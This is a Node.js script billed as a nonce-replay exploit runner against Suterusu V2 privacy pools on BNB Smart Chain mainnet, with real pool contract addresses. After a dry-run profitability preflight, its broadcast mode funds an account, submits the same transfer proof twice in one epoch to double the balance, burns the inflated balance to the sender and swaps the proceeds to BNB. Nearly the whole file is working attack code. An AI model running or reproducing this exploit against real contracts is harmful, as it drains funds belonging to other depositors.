#!/usr/bin/env node
/*
 * Suterusu V2 nonce-replay exploit runner (BSC chain id 56).
 * Default mode: --dry-run (read-only preflight; no key needed, no transactions sent).
 * Broadcast mode requires: --broadcast, CONFIRM_BROADCAST=I_UNDERSTAND_BROADCAST_OWN_FUNDS,
 *   PRIVATE_KEY and RPC_URL from environment. The key is read from env only and is never logged.
 *
 * One pool per invocation (POOL env, default BNB_V2). run.sh loops over POOLS.
 */
'use strict';
const crypto = require('crypto');
const Web3 = require('web3');
const BN = require('bn.js');
const bn128 = require('./lib/utils/bn128.js');
const elgamal = require('./lib/utils/elgamal.js');
const utils = require('./lib/utils/utils.js');
const Service = require('./lib/utils/service.js');

const CHAIN_ID = 56;
const ROUTER = '0x10ED43C718714eb63d5aA57B78B54704E256024E';
const WBNB = '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c';
const POOLS = {
  BNB_V2:   { address: '0x5bb6eE37a6503fe381207c3BAC0Aa6d7B33590Fa', token: null, unit: '10000000000000000', decimals: 18, impl: '0x934cc5704165711296207b5afc87933ae0685a4c', native: true },
  BUSD_V2:  { address: '0x382926Ba4D92E5d7652A85Aa7085Ffb15b6b6C89', token: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56', unit: '1000000000000000000', decimals: 18, impl: '0x483665227aefcc74d02576e91909607c4fdf153a', native: false },
  CAKE_V2:  { address: '0xa19e53Af2381F34AEcA80cDcEBF6c4a3F37037a2', token: '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82', unit: '1000000000000000000', decimals: 18, impl: '0x483665227aefcc74d02576e91909607c4fdf153a', native: false },
  SUTER_V2: { address: '0x1E02013eF23C1784b3c2E2c08b1e4c253ABa2b85', token: '0x4cfBBDFBD5bf0814472fF35C72717Bd095ADa055', unit: '1000000000000000000', decimals: 18, impl: '0x483665227aefcc74d02576e91909607c4fdf153a', native: false },
  xSUTER_V2:{ address: '0x41690D4E1E20B0cBB1fb6004CA80e67bdFa6BA02', token: '0x822d04d22f962d6132f53b0fa6b9409097d12550', unit: '1000000000000000', decimals: 18, impl: '0x483665227aefcc74d02576e91909607c4fdf153a', native: false },
  BAKE_V2:  { address: '0x6F3Ad49e287c2dC12aA5f0bD9e8173C57d1AdECa', token: '0xE02dF9e3e622DeBdD69fb838bB799E3F168902c5', unit: '1000000000000000000', decimals: 18, impl: '0x483665227aefcc74d02576e91909607c4fdf153a', native: false },
};

const POOL_ABI = [
  {name:'unit',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'uint256',name:''}]},
  {name:'epochBase',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'uint256',name:''}]},
  {name:'epochLength',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'uint256',name:''}]},
  {name:'currentEpoch',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'uint256',name:''}]},
  {name:'lastGlobalUpdate',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'uint256',name:''}]},
  {name:'totalBalance',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'uint256',name:''}]},
  {name:'suterAgency',type:'function',stateMutability:'view',inputs:[],outputs:[{type:'address',name:''}]},
  {name:'registered',type:'function',stateMutability:'view',inputs:[{type:'bytes32',name:'yHash'}],outputs:[{type:'bool',name:''}]},
  {name:'getBalance',type:'function',stateMutability:'view',inputs:[{type:'bytes32[2][]',name:'y_tuples'},{type:'uint256',name:'epoch'}],outputs:[{type:'bytes32[2][2][]',name:'accounts'}]},
  {name:'register',type:'function',stateMutability:'nonpayable',inputs:[{type:'bytes32[2]',name:'y_tuple'},{type:'uint256',name:'c'},{type:'uint256',name:'s'}],outputs:[]},
  {name:'fund',type:'function',stateMutability:'payable',inputs:[{type:'bytes32[2]',name:'y'},{type:'uint256',name:'unitAmount'},{type:'bytes',name:'encGuess'}],outputs:[]},
  {name:'transfer',type:'function',stateMutability:'payable',inputs:[{type:'bytes32[2][]',name:'C_tuples'},{type:'bytes32[2]',name:'D_tuple'},{type:'bytes32[2][]',name:'y_tuples'},{type:'bytes32[2]',name:'u_tuple'},{type:'bytes',name:'proof'}],outputs:[]},
  {name:'burnTo',type:'function',stateMutability:'nonpayable',inputs:[{type:'address',name:'sink'},{type:'bytes32[2]',name:'y'},{type:'uint256',name:'unitAmount'},{type:'bytes32[2]',name:'u'},{type:'bytes',name:'proof'},{type:'bytes',name:'encGuess'}],outputs:[]},
];
const ERC20_ABI = [
  {name:'balanceOf',type:'function',stateMutability:'view',inputs:[{type:'address'}],outputs:[{type:'uint256'}]},
  {name:'allowance',type:'function',stateMutability:'view',inputs:[{type:'address'},{type:'address'}],outputs:[{type:'uint256'}]},
  {name:'approve',type:'function',stateMutability:'nonpayable',inputs:[{type:'address'},{type:'uint256'}],outputs:[{type:'bool'}]},
];
const ROUTER_ABI = [
  {name:'getAmountsIn',type:'function',stateMutability:'view',inputs:[{type:'uint256'},{type:'address[]'}],outputs:[{type:'uint256[]'}]},
  {name:'getAmountsOut',type:'function',stateMutability:'view',inputs:[{type:'uint256'},{type:'address[]'}],outputs:[{type:'uint256[]'}]},
  {name:'swapETHForExactTokens',type:'function',stateMutability:'payable',inputs:[{type:'uint256'},{type:'address[]'},{type:'address'},{type:'uint256'}],outputs:[{type:'uint256[]'}]},
  {name:'swapExactTokensForETH',type:'function',stateMutability:'nonpayable',inputs:[{type:'uint256'},{type:'uint256'},{type:'address[]'},{type:'address'},{type:'uint256'}],outputs:[{type:'uint256[]'}]},
];

const sleep = ms => new Promise(r => setTimeout(r, ms));
const arg = (name, dflt) => process.env[name] === undefined || process.env[name] === '' ? dflt : process.env[name];
const broadcastMode = process.argv.includes('--broadcast');
const poolName = arg('POOL', 'BNB_V2');
const cfg = POOLS[poolName];
if (!cfg) { console.error('Unknown POOL:', poolName); process.exit(2); }
if (!broadcastMode) {
  if (process.argv.includes('--broadcast-only')) { console.error('use --dry-run or --broadcast'); process.exit(2); }
}
const RPC = arg('RPC_URL', arg('BSC_RPC_URL', ''));
if (!RPC) { console.error('Set RPC_URL (BSC RPC endpoint). Never put API keys in files.'); process.exit(2); }

function fail(msg) { console.error('ABORT:', msg); process.exit(1); }
function log(...a) { console.log(...a); }

async function signAndSend(web3, acct, tx, gasPrice, gasLimit) {
  const nonce = await web3.eth.getTransactionCount(acct.address, 'pending');
  const signed = await acct.signTransaction({
    to: tx.to, data: tx.data || '0x', value: tx.value || '0',
    gas: gasLimit || tx.gas || 500000, gasPrice: gasPrice.toString(),
    nonce, chainId: CHAIN_ID,
  });
  const receipt = await web3.eth.sendSignedTransaction(signed.rawTransaction);
  if (!receipt || !receipt.status) fail('transaction reverted: ' + receipt.transactionHash);
  return receipt;
}

async function waitEpochStart(web3, minEpoch, epochLength) {
  // Wait until block is in epoch >= minEpoch and early in that epoch (<= 3 blocks in)
  for (;;) {
    const bn = await web3.eth.getBlockNumber();
    const e = Math.floor(bn / epochLength);
    const rem = bn % epochLength;
    if (e >= minEpoch && rem <= 3) return { bn, epoch: e };
    await sleep(700);
  }
}

function buildTransferProof(service, poolAddr, A, B, epoch, value) {
  // synchronous view helper is awaited by caller before; inputs are ready
  return { };
}

async function main() {
  const web3 = new Web3(new Web3.providers.HttpProvider(RPC));
  const chainId = await web3.eth.getChainId();
  if (Number(chainId) !== CHAIN_ID) fail('wrong chain id ' + chainId + ' expected 56');
  const pool = new web3.eth.Contract(POOL_ABI, cfg.address);
  const unit = await pool.methods.unit().call();
  if (String(unit) !== cfg.unit) fail('pool unit changed: ' + unit + ' expected ' + cfg.unit);
  const epochLength = Number(await pool.methods.epochLength().call());
  const epochBase = Number(await pool.methods.epochBase().call());
  if (epochBase !== 0) fail('epochBase is not block-based (' + epochBase + ')');
  const totalBalance = new BN(await pool.methods.totalBalance().call());
  if (totalBalance.isZero()) fail('pool totalBalance is zero');
  // verify proxy implementation slot unchanged
  const slot = await web3.eth.getStorageAt(cfg.address, '0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc');
  const impl = '0x' + slot.slice(-40).toLowerCase();
  if (impl !== cfg.impl.toLowerCase()) fail('implementation changed: ' + impl);
  const balance = cfg.native ? new BN(await web3.eth.getBalance(cfg.address)) : new BN(await new web3.eth.Contract(ERC20_ABI, cfg.token).methods.balanceOf(cfg.address).call());
  const needPoolBalance = totalBalance.mul(new BN(unit));
  if (balance.lt(needPoolBalance)) fail('pool balance ' + balance.toString() + ' < totalBalance*unit ' + needPoolBalance.toString());

  const bnNow = await web3.eth.getBlockNumber();
  const epochNow = Math.floor(bnNow / epochLength);
  const lastGU = Number(await pool.methods.lastGlobalUpdate().call());
  const depositAmount = needPoolBalance; // T units = existing pool balance
  const receiveAmount = totalBalance.mul(new BN(2)).mul(new BN(unit)).mul(new BN(99)).div(new BN(100)); // 1.98*T*u
  const grossProfitTokenAmt = receiveAmount.sub(depositAmount);
  const gasPrice = new BN(await web3.eth.getGasPrice());
  // rough gas units per pool from fresh fork measurement: 10.996M gas-equivalent (includes transfer fee)
  const estGasBNB = new BN('10996228').mul(gasPrice);

  let acquireBNB = new BN(0), exitBNB = new BN(0);
  if (!cfg.native) {
    const router = new web3.eth.Contract(ROUTER_ABI, ROUTER);
    const pathIn = [WBNB, cfg.token];
    const pathOut = [cfg.token, WBNB];
    const amountsIn = await router.methods.getAmountsIn(depositAmount.toString(), pathIn).call();
    acquireBNB = new BN(amountsIn[0]);
    const amountsOut = await router.methods.getAmountsOut(receiveAmount.toString(), pathOut).call();
    exitBNB = new BN(amountsOut[amountsOut.length - 1]);
  } else {
    acquireBNB = depositAmount;
    exitBNB = receiveAmount;
  }
  const grossProfitBNB = exitBNB.sub(acquireBNB);
  log('POOL', poolName, cfg.address, 'chainId', Number(chainId), 'block', bnNow, 'epoch', epochNow, 'lastGlobalUpdate', lastGU);
  log('DEPOSIT_T_UNITS', totalBalance.toString(), 'UNIT', unit, 'DEPOSIT_WEI', depositAmount.toString(), 'RECEIVE_WEI', receiveAmount.toString());
  log('ACQUIRE_COST_BNB_WEI', acquireBNB.toString(), 'EXIT_PROCEEDS_BNB_WEI', exitBNB.toString());
  log('GROSS_PROFIT_BNB_WEI', grossProfitBNB.toString(), 'EST_GAS_BNB_WEI', estGasBNB.toString(), 'EST_NET_BNB_WEI', grossProfitBNB.sub(estGasBNB).toString());
  log('EXPECTED_WAIT: 2 epoch boundaries (~' + (2 * 24) + ' BSC blocks; epoch must roll over after fund and after transfers)');

  if (!broadcastMode) {
    log('DRY-RUN complete: no key read, no transactions signed/sent.');
    return;
  }
  if (process.env.CONFIRM_BROADCAST !== 'I_UNDERSTAND_BROADCAST_OWN_FUNDS') fail('set CONFIRM_BROADCAST=I_UNDERSTAND_BROADCAST_OWN_FUNDS to broadcast');
  if (!process.env.PRIVATE_KEY) fail('PRIVATE_KEY env var required for broadcast');
  const acct = web3.eth.accounts.privateKeyToAccount(process.env.PRIVATE_KEY);
  log('BROADCAST sender', acct.address);
  // check funds
  const bnbBal = new BN(await web3.eth.getBalance(acct.address));
  if (bnbBal.lt(acquireBNB.add(estGasBNB).add(new BN('1000000000000000')))) fail('sender BNB balance insufficient: ' + bnbBal.toString());
  if (!cfg.native) {
    const token = new web3.eth.Contract(ERC20_ABI, cfg.token);
    const tbal = new BN(await token.methods.balanceOf(acct.address).call());
    if (tbal.lt(depositAmount)) {
      const router = new web3.eth.Contract(ROUTER_ABI, ROUTER);
      const amountsIn = await router.methods.getAmountsIn(depositAmount.toString(), [WBNB, cfg.token]).call();
      const maxIn = new BN(amountsIn[0]).mul(new BN(105)).div(new BN(100));
      const data = router.methods.swapETHForExactTokens(depositAmount.toString(), [WBNB, cfg.token], acct.address, Math.floor(Date.now()/1000)+600).encodeABI();
      const r = await signAndSend(web3, acct, {to: ROUTER, data, value: maxIn.toString()}, gasPrice, 400000);
      log('acquired', poolName, 'tokens tx', r.transactionHash);
    }
    let allowance = new BN(await token.methods.allowance(acct.address, cfg.address).call());
    if (allowance.lt(depositAmount)) {
      const data = token.methods.approve(cfg.address, depositAmount.toString()).encodeABI();
      const r = await signAndSend(web3, acct, {to: cfg.token, data}, gasPrice, 100000);
      log('approved pool tx', r.transactionHash);
    }
  }
  // fresh random keys (never printed)
  const mk = () => { const secret = crypto.randomBytes(32).toString('hex'); const kp = utils.keyPairFromSecret(secret); return { kp, ser: bn128.serialize(kp.y) }; };
  const A = mk(), B = mk();
  const service = new Service();
  for (const [name, acc] of [['A', A], ['B', B]]) {
    const [c, s] = utils.sign(cfg.address, acc.kp);
    const data = pool.methods.register(acc.ser, new BN(c.slice(2), 16), new BN(s.slice(2), 16)).encodeABI();
    const r = await signAndSend(web3, acct, {to: cfg.address, data}, gasPrice, 300000);
    log('register', name, 'tx', r.transactionHash, 'gas', r.gasUsed);
  }
  // fund
  {
    const data = pool.methods.fund(A.ser, totalBalance.toString(), '0x1234').encodeABI();
    const value = cfg.native ? depositAmount.toString() : '0';
    const r = await signAndSend(web3, acct, {to: cfg.address, data, value}, gasPrice, cfg.native ? 400000 : 600000);
    log('fund tx', r.transactionHash, 'gas', r.gasUsed);
  }
  const fundBlock = await web3.eth.getBlockNumber();
  const fundEpoch = Math.floor(fundBlock / epochLength);
  const lastGUafter = Number(await pool.methods.lastGlobalUpdate().call());
  let transferEpoch = Math.max(fundEpoch, lastGUafter) + 1;
  // build transfer proof for transferEpoch before the boundary (view call supports future epoch)
  let serializedY, encBalances, Cser, Dser, uSer, callData;
  function prepareTransfer(epoch) {
    const value = totalBalance.toNumber();
    const yPoints = [A.kp.y, B.kp.y];
    // getBalance is async; handled in prepareTransferAsync
  }
  async function buildTransfer(epoch) {
    const serializedY = [A.ser, B.ser];
    const encBalances = await pool.methods.getBalance(serializedY, epoch).call();
    const unserialized = encBalances.map(ct => elgamal.unserialize(ct));
    const value = totalBalance.toNumber();
    const yPoints = [A.kp.y, B.kp.y];
    const index = [0, 1];
    const r = bn128.randomScalar();
    const ciphertexts = yPoints.map((party, i) => {
      if (i === index[0]) return elgamal.encrypt(new BN(-value), party, r);
      if (i === index[1]) return elgamal.encrypt(new BN(value), party, r);
      return elgamal.encrypt(new BN(0), party, r);
    });
    const Cpts = ciphertexts.map(ct => ct[0]);
    const Dpt = ciphertexts[0][1];
    const CL = unserialized.map((ct, i) => ct[0].add(Cpts[i]));
    const CR = unserialized.map(ct => ct[1].add(Dpt));
    const proof = service.proveTransfer(CL, CR, Cpts, Dpt, yPoints, epoch, A.kp.x, r, value, value - value, index);
    const u = bn128.serialize(utils.u(epoch, A.kp.x));
    const Cser = Cpts.map(bn128.serialize);
    const Dser = bn128.serialize(Dpt);
    const callData = pool.methods.transfer(Cser, Dser, serializedY, u, proof).encodeABI();
    return { callData, epoch };
  }
  // try up to 3 epochs in case timing slips
  let transferDone = false;
  for (let attempt = 0; attempt < 3 && !transferDone; attempt++) {
    const prep = await buildTransfer(transferEpoch);
    log('transfer proof prepared for epoch', transferEpoch, 'attempt', attempt + 1);
    const started = await waitEpochStart(web3, transferEpoch, epochLength);
    // send two identical transfers with consecutive nonces concurrently
    const nonce = await web3.eth.getTransactionCount(acct.address, 'pending');
    // fee value = gasLimit/5*gasPrice * 1.2
    const tGasLimit = 5000000;
    const tValue = new BN(tGasLimit).mul(gasPrice).div(new BN(5)).mul(new BN(12)).div(new BN(10));
    const signed1 = await acct.signTransaction({to: cfg.address, data: prep.callData, value: tValue.toString(), gas: tGasLimit, gasPrice: gasPrice.toString(), nonce, chainId: CHAIN_ID});
    const signed2 = await acct.signTransaction({to: cfg.address, data: prep.callData, value: tValue.toString(), gas: tGasLimit, gasPrice: gasPrice.toString(), nonce: nonce + 1, chainId: CHAIN_ID});
    const p1 = web3.eth.sendSignedTransaction(signed1.rawTransaction);
    const p2 = web3.eth.sendSignedTransaction(signed2.rawTransaction);
    let r1, r2;
    try { [r1, r2] = await Promise.all([p1, p2]); } catch (e) { fail('transfer send failed: ' + e.message); }
    if (!r1.status || !r2.status) fail('transfer tx reverted');
    const b1 = r1.blockNumber, b2 = r2.blockNumber;
    log('transfer1 tx', r1.transactionHash, 'block', b1, 'gas', r1.gasUsed);
    log('replay   tx', r2.transactionHash, 'block', b2, 'gas', r2.gasUsed);
    if (Math.floor(b1 / epochLength) === prep.epoch && Math.floor(b2 / epochLength) === prep.epoch) {
      transferDone = true;
      transferEpoch = prep.epoch;
    } else {
      fail('replay landed outside epoch ' + prep.epoch + ' (blocks ' + b1 + ',' + b2 + '); stopping to avoid nonce lock');
    }
  }
  if (!transferDone) fail('transfer stage failed');
  // burn stage
  let burnEpoch = transferEpoch + 1;
  let burnDone = false;
  for (let attempt = 0; attempt < 3 && !burnDone; attempt++) {
    {
      const curEpoch = Math.floor((await web3.eth.getBlockNumber()) / epochLength);
      if (curEpoch >= burnEpoch) burnEpoch = curEpoch + 1;
    }
    const burnVal = totalBalance.mul(new BN(2)).toNumber();
    const encB = await pool.methods.getBalance([B.ser], burnEpoch).call();
    const ctB = elgamal.unserialize(encB[0]);
    const encNew = elgamal.serialize(elgamal.subPlain(ctB, new BN(burnVal)));
    const proofB = service.proveBurn(encNew[0], encNew[1], B.ser, burnEpoch, acct.address, B.kp.x, burnVal - burnVal);
    const uB = bn128.serialize(utils.u(burnEpoch, B.kp.x));
    const burnCall = pool.methods.burnTo(acct.address, B.ser, burnVal, uB, proofB, '0x1234').encodeABI();
    log('burn proof prepared for epoch', burnEpoch);
    await waitEpochStart(web3, burnEpoch, epochLength);
    let r;
    try {
      r = await signAndSend(web3, acct, {to: cfg.address, data: burnCall}, gasPrice, 3000000);
    } catch (e) { fail('burn tx failed: ' + e.message); }
    if (Math.floor(r.blockNumber / epochLength) === burnEpoch) {
      burnDone = true;
      log('burn tx', r.transactionHash, 'block', r.blockNumber, 'gas', r.gasUsed);
    } else {
      fail('burn landed in wrong epoch');
    }
  }
  if (!burnDone) fail('burn stage failed');
  // exit tokens to BNB if ERC20
  if (!cfg.native) {
    const token = new web3.eth.Contract(ERC20_ABI, cfg.token);
    const bal = new BN(await token.methods.balanceOf(acct.address).call());
    if (bal.gt(new BN(0))) {
      const data = token.methods.approve(ROUTER, bal.toString()).encodeABI();
      await signAndSend(web3, acct, {to: cfg.token, data}, gasPrice, 100000);
      const router = new web3.eth.Contract(ROUTER_ABI, ROUTER);
      const amounts = await router.methods.getAmountsOut(bal.toString(), [cfg.token, WBNB]).call();
      const minOut = new BN(amounts[amounts.length - 1]).mul(new BN(95)).div(new BN(100));
      const data2 = router.methods.swapExactTokensForETH(bal.toString(), minOut.toString(), [cfg.token, WBNB], acct.address, Math.floor(Date.now()/1000)+600).encodeABI();
      const r = await signAndSend(web3, acct, {to: ROUTER, data: data2}, gasPrice, 400000);
      log('exit swap tx', r.transactionHash, 'gas', r.gasUsed);
    }
  }
  log('BROADCAST complete for', poolName);
}
main().catch(e => { console.error('ERROR:', e.message ? e.message : e); process.exit(1); });
